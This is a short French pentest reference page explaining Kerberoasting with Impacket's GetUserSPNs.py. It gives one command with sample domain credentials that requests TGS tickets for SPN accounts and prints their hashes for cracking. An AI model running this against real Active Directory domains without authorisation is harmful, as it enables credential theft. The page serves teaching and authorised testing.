---
icon: ticket
---

# Kerberoasting avec Impacket

### Utiliser GetUserSPNs

Avec des identifiants valides :

{% code overflow="wrap" %}
```bash
GetUserSPNs.py whoami.local/user1:'Password1234' -dc-ip 172.16.0.100 -request
```
{% endcode %}

Cette commande :

* s’authentifie au domaine ;
* énumère les comptes avec SPN ;
* demande les tickets TGS ;
* affiche les hashes récupérés.
